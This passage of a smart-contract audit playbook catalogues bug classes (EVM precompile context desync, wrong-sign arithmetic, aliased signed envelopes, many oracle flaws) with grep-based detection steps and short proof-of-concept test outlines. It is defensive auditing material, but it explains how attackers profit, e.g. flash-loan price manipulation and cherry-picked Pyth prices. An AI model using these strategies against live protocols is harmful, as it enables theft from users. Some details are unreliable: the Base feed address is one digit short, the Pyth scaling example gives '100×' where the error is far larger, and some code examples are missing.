- **Edge angle:** This class is entirely invisible on mainnet EVM — it only exists on chains that extend the EVM with precompiles and run dual execution contexts. Competition: essentially zero (most auditors work only on mainnet EVM and don't know cross-module context semantics). Nibiru H-05 (C4 2024-11): `StateDB.getStateObject()` always read from `evmTxCtx`, never `cachedCtx`. Precompile wrote state to `cachedCtx`; outer commit overwrote it with stale `evmTxCtx`. User held both native bank coins AND the phantom ERC20 balance → infinite mint loop.
- **Detection steps:**
  1. Identify: is this chain an EVM-with-precompiles system? Check for `cachedCtx`, `cachedState`, `sdkCtx vs evmCtx`, `forkedState` in the EVM execution path.
  2. Find all precompile contracts: they typically live in `precompiles/` or are registered in `app.go`/`evm_hooks.go`.
  3. For each precompile that writes state: identify WHICH context it writes to (`cachedCtx`? main `ctx`? a fork?).
  4. Find the commit path: where does `statedb.Commit()` or `statedb.commitCtx()` execute? What context does it read from?
  5. Check: if the precompile wrote to `cachedCtx` but commit reads from `evmTxCtx`, are there `Merge(cachedCtx)` or `Apply(cachedCtx)` calls that sync the fork back to main?
  6. If no sync exists: is there a state mutation the precompile makes (e.g., burn ERC20 → create bank coins) where BOTH the burn AND the coin-creation can be kept if commit overwrites the burn?
- **RUN-IT (PoC):** Foundry fork test (or integration test in Go): (1) deploy `ERC20FunToken` with balance=1000; (2) call `sendToBank(1000)` precompile (should burn 1000 ERC20, create 1000 bank coins); (3) within same tx, call `transfer(0, 0)` to dirty the `stateObjects` cache with the original 1000 balance; (4) tx commits: `staleObjects(1000)` overwrites precompile's post-burn state (0); (5) assert `erc20.balanceOf(user) == 1000` AND `bankBalance(user) == 1000` — user holds both, double-spending.

---

### E3.10 — Incorrect Logic Update (ILU — the 34.48% class)

- **Finds:** State mutations that execute but apply the wrong operator, update the wrong variable, or use the wrong magnitude or sign — so the state changes but moves in the wrong direction or by the wrong amount. This is the second-largest class in the arXiv 2508.06192 taxonomy (34.48% of all E3 findings) and has no dedicated child in v1. Variants: wrong operator (`+` where `−` is correct; `*` where `/` is correct; `|` where `&` is correct); wrong variable updated (updates `pendingRewards` when `claimedRewards` is the intended target); wrong magnitude (applies a fee-adjusted amount where the raw amount was intended, or vice versa); wrong sign (flips profit/loss direction in a PnL calculation).
- **Where / trigger:** Any arithmetic state update. Highest-yield contexts: PnL / funding calculations in perp DEXes (sign errors are common — long/short funding direction); fee accrual and distribution (wrong direction rounds fee toward attacker); reward/emission accounting (wrong variable updated leaves a parallel tracker stale); interest index updates (compound vs. simple, rate applied to wrong base); token price/exchange-rate updates (inverted formula → attacker arbitrages); debt/collateral adjustments (subtracted instead of added, or vice versa). Look for: functions with complex arithmetic involving multiple intermediate variables, functions ported from pseudocode or math papers (transcription errors), functions that operate symmetrically for two sides (long/short, borrow/lend) where sign conventions must be correct for each.
- **Edge angle:** ILU bugs are invisible to E3.1's co-update sweep (which checks COMPLETENESS — are all variables updated?) because the variable IS updated. The bug is in the DIRECTION or MAGNITUDE of the update. They are also invisible to E2's doc-vs-code checks unless you derive the formula independently and compare. The detection gap: most auditors read "this function updates X" and verify X is updated, but do not independently re-derive what the update SHOULD be from the spec and verify sign/magnitude. Competition is thin because it requires algebraic re-derivation from the spec, not just code reading.
- **Detection steps:**
  1. For every arithmetic state update: independently derive the correct formula from the spec (whitepaper, NatSpec, docs site — using E2.0's rule-extraction step). Write it out algebraically.
  2. Re-derive the formula from the code. Compare direction (sign), variable identity, and magnitude. Any mismatch is a candidate.
  3. **Sign audit (highest yield):** For every `+=` / `-=` in a PnL, funding, or fee calculation: ask "who should pay and who should receive?" Then verify the code moves value in that direction. A `+=` where the spec says `−=` is an ILU.
  4. **Variable identity audit:** For every update `A op= expr`: ask "is A the correct variable to update, or should it be B?" Common trap: two variables track similar quantities (e.g., `pendingRewards` vs `totalRewardsAccrued` vs `claimedRewards`) and the update hits the wrong one. `grep -n "pendingRewards\|claimedRewards\|rewardDebt\|rewardPerToken" src/` and trace which one is updated in each function.
  5. **Magnitude audit:** For every fee/rate application: verify whether the fee is applied to the pre-fee or post-fee base, and whether it matches the spec. Off-by-one in decimal scaling (`1e6` vs `1e18`) falls here.
  6. **Boundary / symmetry test:** For protocols with symmetric operations (long ↔ short, deposit ↔ withdraw, mint ↔ burn): write the invariant `net_long_pnl + net_short_pnl == 0` (or the appropriate conservation law) and test at boundary values. A sign error breaks the conservation law.
- **RUN-IT (PoC):** Foundry fork test using the direction/magnitude approach: (a) establish the pre-state; (b) call the function under test; (c) assert the post-state delta matches the spec-derived formula exactly — specifically asserting the SIGN and MAGNITUDE of every affected variable. Example for a perp funding rate sign error: `assertEq(int256(longPosition.margin) - int256(longPosition.margin_before), -int256(fundingPayment))` (longs PAY funding, margin decreases). If the code adds instead of subtracts: `longPosition.margin` increases when it should decrease → longs are subsidized at the expense of shorts or the vault. Halmos symbolic check: `check_updateDeltaMatchesSpec(uint256 a, uint256 b)` proving the output matches the algebraic formula for ALL inputs, not just one.

---

### E3.11 — Working Copy Aliases the Signed Original (Shared Slice / Map / Reference)

- **Finds:** A handler copies a struct built from the signed or trusted envelope (signer list, caller, height), then decodes attacker-controlled payload into that copy. The copy shares its backing array, map or object with the original, so the decode writes through into the signed envelope. Restoring or discarding the copy afterwards does not undo it. Every later reader of the envelope (sequence or nonce key, dedup key, stored record, fee payer) now sees attacker data: another account's sequence moves (backwards with a plain overwrite, which re-opens its old signed txs to replay), a replay guard is keyed on the wrong account, or a record names the wrong signer.
- **Where / trigger:** Go: `copy.Field = original.Field` for a slice or map, then `Unmarshal` / `Decode` into `&copy` (decoders reuse an existing slice's backing array). JS/TS: spread or assignment that keeps nested arrays or objects shared, then a parser or `Object.assign` fills them. Solidity: a `storage` reference where a `memory` copy was meant. Rust: rare under the borrow rules; look at `unsafe`, `Rc<RefCell<_>>` and shared `Arc<Mutex<_>>` working copies.
- **Edge angle:** A fix for payload-injected signer spoofing often restores the working copy from a clean clone after decoding. That closes the reader the report named (the op's auth check) and leaves the envelope rewritten for every other reader. A clean clone in the fix shows the authors knew about sharing; check the copy that is decoded into, not only the one restored from.
- **Detection steps:**
  1. List every decode of outside data into a struct pre-filled with trusted context (the INJECT sweep hits).
  2. For each pre-filled field that is a slice, map, pointer or object: is it taken from the signed envelope by assignment rather than by clone?
  3. If so, after the decode, read the envelope field back: is it still what was signed?
  4. List every reader of that envelope field (sequence or nonce key, dedup key, record, payer, fee) and ask what each does with attacker data. Is any sequence write a plain overwrite that can move it backwards?
- **RUN-IT (PoC):** Submit a signed tx whose payload carries the trusted-context key naming another account. Against a control without that key, assert: the signer's own sequence advances by one, the other account's sequence and balances do not change, the stored record names the real signer. Then re-submit an older signed tx of the other account (original bytes and a re-encoding): both must be refused.

---

## Cross-Cutting Notes

1. **E2 ↔ E3 overlap:** The Euler donateToReserves bug is simultaneously an E2 finding (whitepaper invariant `healthScore >= 1` violated by post-audit code) and an E3 finding (health check NOT run after collateral reduction — partial update omission). For any finding that fits both, file under the dimension where the evidence is strongest/cleanest.

2. **E3 ↔ E1 (Invariant Fuzzing) synergy:** The E3 children generate the INVARIANTS that E1's fuzzer should test. Specifically: E3.1 → `invariant_allDependentVarsUpdateTogether()`, E3.2 → `invariant_approvalClearedAfterTransfer()`, E3.4 → `invariant_sigOnlyValidForOneOperation()`, E3.10 → `invariant_updateDeltaMatchesSpec()`. The cleanest workflow: run E3 manually to find candidates, then write E1 invariant tests to prove them in a fork.

3. **SAILFISH tool:** The SAILFISH static analysis paper ([arXiv 2104.08638](https://arxiv.org/pdf/2104.08638)) builds a storage dependency graph and checks for Order Violations (OV) and Atomicity Violations (AV). It's available as a research tool and found 47 real bugs in ~90k contracts. Running it is a mechanical first-pass; all hits need manual confirmation.

4. **E3 Clarity/Move note:** The Dynamic Dependent Update Omission (E3.1) and Missing Processed-Set (E3.5) patterns apply to Clarity (Stacks) and Move (Sui/Aptos) verbatim — they're language-agnostic state-management mistakes. For Move specifically, the resource model makes some omissions compile-time errors (can't drop a resource) but approval-revocation and timestamp-inconsistency bugs survive. E3.10 (ILU) is equally language-agnostic — wrong-sign arithmetic is a universal class.

---

# W2-A5-v3 — E5: Oracle Nuance (EDGE cluster, solo assignment) — FINAL (v3 fixes applied)

**Parent:** E5 — Oracle nuance (#99 + #114)
**Why this cluster is EDGE:** Oracle bugs are found in review at 5.9% rate but exploited in the wild at 34.3% — the single biggest hide-vs-hit gap. Reviewers check staleness and stop. The under-hunted variants are pull-model adversarial selection, Pyth confidence/expo abuse, minAnswer/maxAnswer circuit breaker, sequencer-uptime (L2), TWAP window length, cross-pool routing manipulation, and fallback divergence. These are the children that pay.

---

### E5.1 — Staleness floor missing (the basic staleness check that still gets skipped)
- **Finds:** Protocol accepts Chainlink `latestRoundData()` answers without validating `updatedAt`, allowing stale prices during oracle downtime or network congestion to be used for collateral valuation, liquidation, or swap pricing — real fund loss to other users/LPs.
- **Where / trigger:** Any contract calling `AggregatorV3Interface.latestRoundData()` without `require(block.timestamp - updatedAt <= MAX_STALENESS)`. Also: uses deprecated `latestAnswer()` (always unsafe, returns no timestamp). Pattern in code: `(, int256 price,,,) = feed.latestRoundData(); return price;` — missing the timestamp destructure entirely.
- **Edge angle:** Reviewers check for staleness on Chainlink but miss it on wrapped feeds (e.g., a protocol-internal `PriceOracle` that wraps Chainlink and drops the timestamp), on secondary/LP-token price calculations that use a Chainlink feed internally, and on feed contracts that use `block.timestamp` as `updatedAt` (e.g., custom aggregators that silently always pass the check). Also missed: protocols that check staleness on one feed (e.g., WBTC/USD) but not on the intermediate feed used for denomination conversion (e.g., WBTC/ETH or ETH/USD). The USSD exploit (2023) read ETH/USD with no staleness check on a protocol live on Ethereum mainnet.
- **Detection steps:**
  1. Grep: `latestRoundData\|latestAnswer\|getPrice` across all oracle-touching contracts.
  2. For each callsite: verify `updatedAt` is destructured AND compared against `block.timestamp - MAX_STALENESS`.
  3. Grep for `latestAnswer()` (deprecated, never has timestamp): instant finding if present in production code.
  4. Check wrapped oracle contracts: does the internal wrapper re-expose `updatedAt` or discard it?
  5. Check multi-hop: `(token/ETH price) * (ETH/USD price)` — both feeds need staleness checks.
  6. Read `MAX_STALENESS` constants: if > 24h, confirm the feed's documented heartbeat; a 25h max-staleness on a 1h-heartbeat feed is effectively no check.
- **RUN-IT (PoC):**
  Assert: borrow succeeds when it should revert due to stale oracle.

---

### E5.2 — Staleness SELECTION: attacker chooses the most favorable price within the freshness window (Pyth pull-model attack)
- **Finds:** In Pyth pull-model integrations, the caller provides the price update bytes — meaning they can cherry-pick any price from Hermes within the staleness window that maximizes their profit. This is NOT prevented by staleness checks alone.
- **Where / trigger:** Any protocol using Pyth's `updatePriceFeeds(bytes[] calldata updateData)` where the same transaction submits and consumes the price. Common in: options protocols, perps, CDP vaults, any "updateAndUse" pattern. Look for: `pyth.updatePriceFeeds(updateData); price = pyth.getPriceNoOlderThan(id, maxAge);` — the caller owns `updateData`.
- **Edge angle:** Most reviewers check that staleness is enforced with `getPriceNoOlderThan()` and declare it safe. The MISSED point: within an allowable staleness window (say 60 seconds), prices can move 5%+ for volatile assets. The attacker browses Hermes historical endpoint, finds the price published 59 seconds ago that is maximally favorable (e.g., ETH price spike that would allow extra borrowing), submits that as the "fresh" update, and borrows against inflated collateral. This is adversarial selection within a valid window — not staleness in the traditional sense. Pyth's own docs warn about this explicitly under "Adversarial Price Selection."
- **Detection steps:**
  1. Grep for `updatePriceFeeds` — any protocol where user controls `updateData` bytes.
  2. Check: does the protocol use `parsePriceFeedUpdates` with a specific timestamp range to bind the price to a transaction-specific timestamp? If not, it's vulnerable.
  3. Check `maxAge` setting: anything > 10 seconds for a volatile-asset DeFi action is potentially exploitable.
  4. Check whether the protocol uses commit-reveal or delayed settlement to break the adversarial selection window.
  5. Check: can the same user submit `updateData`, execute a borrow/swap, then profit from the 59-second-old favorable price?
- **RUN-IT (PoC):**
  Key assertion: `maxBorrow` with attacker-selected price > `maxBorrow` with TWAP or mid price.

---

### E5.3 — Pyth confidence interval not validated (wide uncertainty accepted as price)
- **Finds:** Protocol accepts Pyth price without checking `conf` (confidence), allowing use of prices with extreme uncertainty (conf/price ratio could be 50%+) for critical operations, causing under-collateralization or liquidation arbitrage.
- **Where / trigger:** Calls to `pyth.getPrice()` or `pyth.getPriceNoOlderThan()` that read only `.price` without checking `.conf`. Pattern: `int64 price = pyth.getPrice(id).price;` — never uses `.conf`. Sherlock found this exact pattern in Debita Finance (2024 audit, issue #548).
- **Edge angle:** Reviewers who understand Pyth know about staleness. They almost never check that the confidence interval is validated. Pyth docs recommend: use `price - conf` as the conservative price for collateral valuation (so if conf is huge, collateral value is massively discounted). Protocols that ignore conf and use raw `.price` during high-volatility events (e.g., a price dislocation on a thin market) allow:
  - Borrowers to post collateral at inflated prices (conf could put true price 30% lower).
  - Liquidators to liquidate healthy positions (if conf makes debt appear larger).
  The real attack window is during market stress — exactly when protocols can't afford oracle failure.
- **Detection steps:**
  1. Grep for `getPrice\|getPriceUnsafe\|getPriceNoOlderThan` — extract all callsites.
  2. Check: is `.conf` destructured and validated? `require(price.conf * 10 < price.price)` (conf < 10% of price) is the recommended check.
  3. Check: does the protocol use `price.price ± price.conf` for conservative valuation, or just `price.price`?
  4. Read Pyth SDK wrappers: sometimes the wrapper abstracts away `.conf` entirely, making it invisible to the protocol author.
  5. Check high-volatility feed categories: crypto futures, illiquid tokens, cross-chain assets — wider conf in practice.
- **RUN-IT (PoC):**
  Assertion: borrow succeeds at collateral value that ignores conf floor.

---

### E5.4 — Pyth expo mishandling: negative exponent not applied, price treated as raw integer
- **Finds:** Protocol reads Pyth `.price` (a raw int64) without applying the `.expo` field, using the mantissa directly as a USD price — off by 5–8 orders of magnitude.
- **Where / trigger:** Pyth returns `PythStructs.Price { price: int64, conf: uint64, expo: int32, publishTime: uint64 }`. Price is `price * 10^expo`. If `expo = -8`, price `12277000000` = $122.77. Protocol that does `uint256 p = uint256(uint64(pythPrice.price))` without scaling gets 12,277,000,000 — 100× too large. Sherlock: https://github.com/sherlock-audit/2024-10-debita-judging/issues/499 (Debita Finance, "protocol does not account for exponent").
- **Edge angle:** Reviewers who haven't specifically worked with Pyth's fixed-point format assume `.price` is already scaled. This is a data-format footgun — Chainlink returns a scaled integer (you divide by `10^decimals()`), Pyth returns mantissa + exponent (you compute `price * 10^expo`). Developers port Chainlink logic to Pyth and forget the expo. The expo can also be POSITIVE for very low-value assets (e.g., SHIB might have expo=0 or expo=+2), and negative for stable assets. Additional trap: `expo` is a signed int32; casting it to uint before using it in exponentiation will revert or overflow.
- **Detection steps:**
  1. Find all `pythPrice.price` reads — does the callsite also read `pythPrice.expo`?
  2. If not: instant finding.
  3. If yes: check the scaling logic. Common errors: `price / 10**(-expo)` (wrong when expo is positive), or `price * 10**uint32(-expo)` (unsafe cast).
  4. Check for negative price: `int64 price` can be negative (Pyth returns negative for some derivative assets). If cast to `uint256` directly → massive number (underflow-like).
  5. Check: `require(price > 0)` before cast to prevent signed underflow.
- **RUN-IT (PoC):**
  Assertion: returned price is orders of magnitude wrong; borrow succeeds at 100× fair value.

---

### E5.5 — Chainlink minAnswer/maxAnswer circuit breaker: oracle reports floor/ceiling during crash
- **Finds:** Chainlink aggregators have on-chain `minAnswer`/`maxAnswer` bounds. When an asset crashes below `minAnswer`, the oracle continues reporting `minAnswer` — a stale floor price — while the attacker uses the now-worthless asset as collateral at the floor price. Venus lost $11.2M and Blizz Finance was completely drained ($8.3M) via this during the LUNA crash.
- **Where / trigger:** Any Chainlink integration that doesn't cross-check `answer >= minAnswer && answer <= maxAnswer` after calling `latestRoundData()`. Pattern: the protocol reads `price` from `latestRoundData` but never compares against `aggregator.minAnswer()` / `aggregator.maxAnswer()`. The bounds are accessible via `IChainlinkAggregator(feed.aggregator()).minAnswer()`.
- **Edge angle:** Most modern audits check for staleness. Very few check min/max answer bounds — it requires knowing that Chainlink aggregators have an internal `minAnswer`/`maxAnswer` set at deploy time (e.g., `$0.01` for many tokens). Reviewers see `latestRoundData()` with a staleness check and mark it clean. The circuit breaker is triggered by a market event (crash/depeg), not by oracle failure, so staleness alone doesn't detect it. Also missed: feeds can have `minAnswer = 1` (essentially no protection), so checking whether the bounds are meaningful for the specific feed matters.
- **Detection steps:**
  1. Grep: `latestRoundData` — check each callsite for comparison against `minAnswer`/`maxAnswer`.
  2. For each feed address: call `IChainlinkAggregator(feed.aggregator()).minAnswer()` on-chain — what is the floor?
  3. Calculate: what would the protocol do if feed returned `minAnswer` for a token that has gone to zero?
  4. Check: can an attacker buy near-zero tokens, deposit as collateral, borrow max at `minAnswer` price, leave bad debt?
  5. Look for protocols that hold any assets with crash risk (not just stable assets): LUNA-class scenarios apply to any long-tail token.
- **RUN-IT (PoC):**
  Assertion: protocol allows borrow at `minAnswer` price for asset trading far below it.

---

### E5.6 — L2 sequencer uptime feed missing: stale Chainlink prices on Arbitrum/Optimism/Base during outage
- **Finds:** On L2s (Arbitrum, Optimism, Base), if the sequencer goes down, Chainlink price feeds stop updating but the staleness timestamp doesn't advance (L1 updates pause). After sequencer restart, there's a grace period where cached pre-outage prices are active. Protocol that doesn't check the sequencer uptime feed accepts stale prices as fresh during this window.
- **Where / trigger:** Any contract on Arbitrum/Optimism/Base that uses Chainlink `latestRoundData()` without also checking `sequencerUptimeFeed.latestRoundData()`. Chainlink provides uptime feeds: Arbitrum (`0xFdB631F5EE196F0ed6FAa767959853A9F217697D`), Optimism (`0x371EAD81c9102C9BF4874A9075FFFf170F2C5f9B`), Base (`0xBCF85224fc0756B9Fa45aA7892530B47e10b6f4`). Found in: BendDAO (C4 2024), Perennial v2.3 (Sherlock 2024), Interest Rate Model (Sherlock 2024), Malda (Sherlock 2025).
- **Edge angle:** Reviewers who audit EVM code but don't think L2-specifically miss this entirely. The sequencer outage scenario sounds theoretical but has happened (Arbitrum had a 10-hour outage in 2023). During outage: prices freeze. After restart: there's a window (Chainlink recommends at least 1h grace before trusting) where arbitrageurs with L1 knowledge can exploit the stale price. Also missed: the uptime feed itself has a specific answer format — answer=0 means up, answer=1 means down, plus `startedAt` gives time of last state change. Developers who implement the check often check `answer != 0` but forget to also enforce a grace period after restart.
- **Detection steps:**
  1. Check if the target protocol is deployed on any L2 (Arbitrum, Optimism, Base, zkSync, etc.).
  2. Grep for `latestRoundData` — is there any reference to a sequencer uptime feed address near it?
  3. Check if there is logic like `if (sequencerUp && timeSinceRestart > GRACE_PERIOD)` before consuming Chainlink data.
  4. If no uptime check exists: instant finding.
  5. If uptime check exists: verify GRACE_PERIOD >= 3600 (1h) — shorter windows are still exploitable.
  6. Verify the uptime feed address is the correct one for the specific L2 chain.
- **RUN-IT (PoC):**
  Assertion: borrow succeeds at stale pre-outage price after sequencer restart.

---

### E5.7 — Single-pool spot price used as oracle: flash-loan manipulation
- **Finds:** Protocol reads `balanceOf(token0)/balanceOf(token1)` or AMM reserve ratio as a price oracle, allowing a flash loan to move the spot price within one transaction and extract value before the swap reverts.
- **Where / trigger:** `reserve0 / reserve1` from Uniswap v2 style pools, `slot0.sqrtPriceX96` from Uniswap v3 (current tick), or `getReserves()` from any AMM as a price source in the same transaction. Pattern: `IUniswapV2Pair(pool).getReserves()` used to price collateral in a `liquidate()` or `borrow()` call within one tx.
- **Edge angle:** Well-known for Uniswap v2 reserves but under-checked in protocols that use: (1) Curve `get_virtual_price()` — manipulable in older pools pre-read-only-reentrancy fix, (2) Balancer `getSpotPrice()`, (3) any custom LP token pricing that decomposes to spot. Also missed: protocols that use Uniswap v3 `slot0.sqrtPriceX96` (current price) instead of the TWAP — the slot0 is the spot and IS manipulable within a single block. Website https://shouldiusespotpriceasmyoracle.com/ was literally built to shame this pattern.
- **Detection steps:**
  1. Grep for `getReserves\|slot0\|sqrtPriceX96\|get_virtual_price\|getSpotPrice` in oracle/pricing contracts.
  2. For each: is this in the same call stack as a state-changing operation (borrow/liquidate/mint)?
  3. Check: is it wrapped in a TWAP call (`observe()`, `consult()`) or using raw current state?
  4. For v3: `slot0` returns CURRENT price; `observe([windowSeconds, 0])` returns TWAP — check which is used.
  5. Check if a flash loan in the same tx could push the pool price to the attacker's target, execute the state-change, then revert the pool.
- **RUN-IT (PoC):**
  Assertion: positive profit after loan repayment.

---

### E5.8 — TWAP window too short: manipulation cost affordable within block budget
- **Finds:** Protocol uses a TWAP oracle but the window is short enough (e.g., 1-5 minutes) that the manipulation cost (lost fees + opportunity cost of holding position) is less than the extractable value — especially on low-liquidity pools on PoS chains where block proposers can include multiple blocks in sequence.
- **Where / trigger:** `OracleLibrary.consult(pool, period)` or `pool.observe([period, 0])` with small `period` values (< 600 seconds). Also: protocols that compute `period` dynamically and allow it to be shortened via governance/config. Uniswap v3's `observe()` requires sufficient cardinality — if `observationCardinality < needed`, reverts, causing DoS or forcing fallback to spot.
- **Edge angle:** Reviewers see TWAP and assume "safe." They miss:
  1. **Window length quantification**: For a given pool TVL, what is the actual cost to move a 5-min TWAP 10%? Euler's oracle attack simulator calculates this — for many mid-cap pools it's < $100k in PoS.
  2. **Cardinality check**: Uniswap v3 TWAP requires `pool.increaseObservationCardinality(n)` to have been called. If cardinality is 1 (default), the protocol cannot request a window > 1 block. Many deployed protocols don't verify cardinality matches their intended window.
  3. **PoS multi-block proposer**: On PoS Ethereum, a validator can propose consecutive blocks (expected ~1/32 consecutive pairs per epoch). This means they can manipulate price in block N and have the manipulated price contribute to TWAP over blocks N, N+1 without back-run risk.
  4. **Base-chain 2-second blocks**: Shorter block times make window-length attacks cheaper proportionally.
- **Detection steps:**
  1. Grep for `consult\|observe` — extract `period` value.
  2. If `period < 1800` (30 min): flag for cost analysis.
  3. Read pool address → call `pool.slot0().observationCardinality` — compare to `period / blockTime`.
  4. Calculate manipulation cost: `approx_cost = (liquidity_in_range * period_seconds * fee_tier) / target_move_fraction`.
  5. Compare cost to: expected borrowable / extractable value from the protocol.
  6. Check: who can change the TWAP period? If governance can shorten it, flag the governance path.
- **RUN-IT (PoC):**
  Assertion: cardinality revert OR extractable > manipulation cost.

---

### E5.9 — Cross-pool / routing manipulation: attacker manipulates an upstream pool to corrupt a multi-hop derived price
- **Finds:** Protocol derives a price by composing two or more pool observations (e.g., TOKEN/WETH × WETH/USDC) — the attacker manipulates one leg cheaply to corrupt the composed price, even if the individual legs appear to have acceptable liquidity in isolation.
- **Where / trigger:** Multi-hop pricing: `priceTokenInUSD = getTokenInETH(token) * getETHInUSD()`. If `getTokenInETH` uses a thin pool (e.g., a token/WETH Uniswap pool with $200k TVL) while `getETHInUSD` uses a robust Chainlink feed, the composition is only as strong as the weakest leg. Also: LP token pricing that uses the pool's internal spot (e.g., `Balancer.getSpotPrice()` for a weighted pool) as an intermediate step.
- **Edge angle:** Reviewers check individual oracle feeds for staleness and liquidity but miss the COMPOSITION risk. Each leg may look fine independently; the product of two legs where one is manipulable is entirely manipulable. Specifically missed: protocols that derive prices of new tokens by routing through a "bridge" token (e.g., TOKEN→WBTC→USDC) where WBTC/USDC is a thin pool. The attacker attacks the bridge leg, not the token directly.
- **Detection steps:**
  1. Map the full price derivation tree for each asset the protocol supports.
  2. Identify any leg that reads from an on-chain AMM pool (spot or TWAP) rather than a pure off-chain feed.
  3. For each on-chain leg: check TVL in that pool on the specific chain/network.
  4. Calculate: what does 10% manipulation of the weak leg do to the composed price?
  5. Check: does the protocol validate that the composed price stays within sanity bounds of an independent reference?
- **RUN-IT (PoC):**
  Assertion: composed price 2x fair value → protocol accepts overborrow.

---

### E5.10 — Decimals mismatch across feeds: combining 8-decimal and 18-decimal feeds without normalization
- **Finds:** Protocol combines Chainlink price feeds with different decimal precisions (8 vs 18) without normalization, causing prices to be off by 10^10 — resulting in either zero collateral value or astronomically inflated collateral value.
- **Where / trigger:** Chainlink convention: most USD pairs use 8 decimals, most ETH pairs use 18 decimals. Mixing: `(TOKEN/ETH price in 18 dec) * (ETH/USD price in 8 dec) / 1e18` gives a result in 8 decimals — correct. But `(TOKEN/ETH * ETH/USD) / 1e8` truncates to near-zero. Common error: using `1e18` as the scaling factor when the feed is 8 decimals. Found in: Y2K Finance audit (Cyfrin), Notional audit (Cyfrin). The USSD exploit used the wrong feed address entirely (ETH/USD instead of BTC/USD) — similar root cause (decimal assumptions baked into wrong feed).
- **Edge angle:** Reviewers often assume all Chainlink USD feeds are 8 decimals. The trap is ETH-denominated feeds (18 decimals) — any protocol that adds a new ETH-denominated feed after launch and assumes 8 decimals silently corrupts all valuations. Also: Chainlink `decimals()` is callable on-chain but most protocols hardcode the expected decimals rather than reading it dynamically.
- **Detection steps:**
  1. List all Chainlink feed addresses used by the protocol.
  2. For each: call `feed.decimals()` on-chain and compare to what the protocol assumes (grep for hardcoded `1e8`, `1e18`, `10**8`).
  3. For multi-hop compositions: verify each intermediate scaling step normalizes to a common precision.
  4. Check if `decimals()` is read dynamically or hardcoded — if hardcoded for one feed, it's wrong for another.
  5. Specifically check: any ETH-denominated feed (`*/ETH`) used alongside a USD feed.
- **RUN-IT (PoC):**
  Assertion: price sanity bounds check catches the mismatch.

---

### E5.11 — Fallback oracle divergence: attacker steers protocol to weaker fallback and exploits it
- **Finds:** Protocol with a primary oracle + fallback triggers fallback during normal conditions or by engineering oracle failure, then exploits the weaker/more manipulable fallback oracle.
- **Where / trigger:** Any pattern like:
  Or: `if (chainlinkPrice == 0 || isStale) { return uniswapSpot(); }`. The fallback is often a single-pool spot or a shorter-window TWAP — an attacker engineers the `try` to revert (e.g., Chainlink DoS via multisig, oracle returns 0) and then attacks the fallback.
- **Edge angle:** Reviewers audit the primary oracle path thoroughly and note "there is a fallback" as a positive. They almost never audit the fallback path with the same rigor. Also missed: the CONDITION that triggers fallback. If `price <= 0` triggers fallback, an attacker who can cause the feed to return 0 (e.g., a min-price circuit breaker situation) now has the protocol using a manipulable TWAP. Juicebox protocol had a DoS via Chainlink revert with no fallback (Cyfrin). The dual-oracle divergence check (price difference > X% = revert) is itself an attack surface — attacker can DoS the protocol by temporarily moving a weak oracle away from the robust one.
- **Detection steps:**
  1. Grep for `try/catch`, `fallback`, `backup`, `secondary` near oracle calls.
  2. Map: under what conditions does the protocol switch oracles?
  3. Audit the fallback oracle path with the same rigor as primary (staleness, manipulation cost, feed type).
  4. Check: can the transition condition itself be triggered by an attacker without privileged access?
  5. Check: does the protocol alert/pause on fallback trigger or silently continue? Silent continuation is dangerous.
  6. Check divergence thresholds: if `|primary - secondary| > 10%` causes revert, can an attacker move a cheap oracle 11% to DoS all operations?
- **RUN-IT (PoC):**
  Assert: fallback price is manipulated; borrow exceeds fair value by manipulated factor.

---

### E5.12 — Heartbeat mismatch: identical staleness check applied to feeds with different update frequencies
- **Finds:** Protocol applies one staleness threshold to all price feeds, but different Chainlink feeds have different heartbeats (e.g., ETH/USD updates every ~1h, AMPL/USD updates every ~24h). If `MAX_STALENESS` is calibrated for the fast feed, the slow feed always appears stale and reverts all operations for that asset. If calibrated for the slow feed, the fast feed can be 23h stale before the protocol notices.
- **Where / trigger:** Single constant `uint256 public STALENESS_THRESHOLD = 3600;` (1h) applied via `require(block.timestamp - updatedAt <= STALENESS_THRESHOLD)` to ALL feeds. JOJO Protocol Cyfrin audit: used identical heartbeat for two feeds where one updates hourly, the other daily. Also missed: Chainlink can extend the heartbeat during low-volatility periods — a hardcoded tight threshold causes false staleness rejections (DoS) when the feed is actually current.
- **Edge angle:** Reviewers who find a staleness check mark it as "present" and move on. Per-feed heartbeat calibration is never mentioned in 90% of audit reports. The finding has two attack vectors:
  1. **Under-checking** (threshold too loose for the asset): stale price accepted, enables the standard staleness attack.
  2. **Over-checking** (threshold too tight): all operations involving that asset revert → protocol DoS. This can be engineered: wait for a slow-heartbeat feed to go 24h without update (normal behavior) → all borrows/liquidations/withdrawals for that asset brick.
  Also: Chainlink heartbeat is documented but can change — if the protocol hardcodes 1h and Chainlink changes to 4h, immediate griefing DoS.
- **Detection steps:**
  1. Find the staleness threshold — is it a single constant or per-feed?
  2. For each feed, look up its actual heartbeat from `docs.chain.link/data-feeds` or call `feed.heartbeat()` if available.
  3. Compare: `protocol_threshold` vs `feed_heartbeat` × 1.1 (10% buffer).
  4. If threshold < heartbeat × 1.1: DoS vector (rejects fresh prices).
  5. If threshold >> heartbeat × 24: staleness attack vector (accepts 24h-old prices).
  6. Simulate DoS: fast-forward `vm.warp(block.timestamp + threshold + 1)` and verify oracle read reverts.
- **RUN-IT (PoC):**
  Two distinct assertions: DoS revert when feed is actually current; stale price accepted.

---

## NEW CHILDREN — E5.13 through E5.20

---

### E5.13 — Vault/LST rate-provider oracle: share-exchange-rate read as price (donation- and inflation-manipulable)
- **Finds:** Protocol prices an asset by reading a share/exchange rate — `ERC4626.convertToAssets(1e18)`, `cToken.exchangeRateStored()`, `stETH.getPooledEthByShares()`, `rETH.getExchangeRate()`, `wstETH.stEthPerToken()`, `pricePerShare()` — instead of querying an external price feed. The rate is manipulable by donating assets to the vault (inflates `convertToAssets` without minting shares), by the classic first-depositor share-inflation attack repurposed as a PRICE attack, or the rate is simply stale (reading `exchangeRateStored` vs `exchangeRateCurrent`). Any lending protocol, borrow market, or options vault that uses these rates for collateral valuation or liquidation triggers is vulnerable.
- **Where / trigger:** Grep: `convertToAssets|convertToShares|pricePerShare|getExchangeRate|exchangeRateStored|getPooledEthByShares|stEthPerToken|previewRedeem`. Any hit in a collateral-valuation, borrow-limit, or liquidation path is a candidate. Highest risk: a thinly-seeded ERC-4626 vault listed as collateral in a lending market, or a Compound-fork that reads `exchangeRateStored()` without accruing interest first.
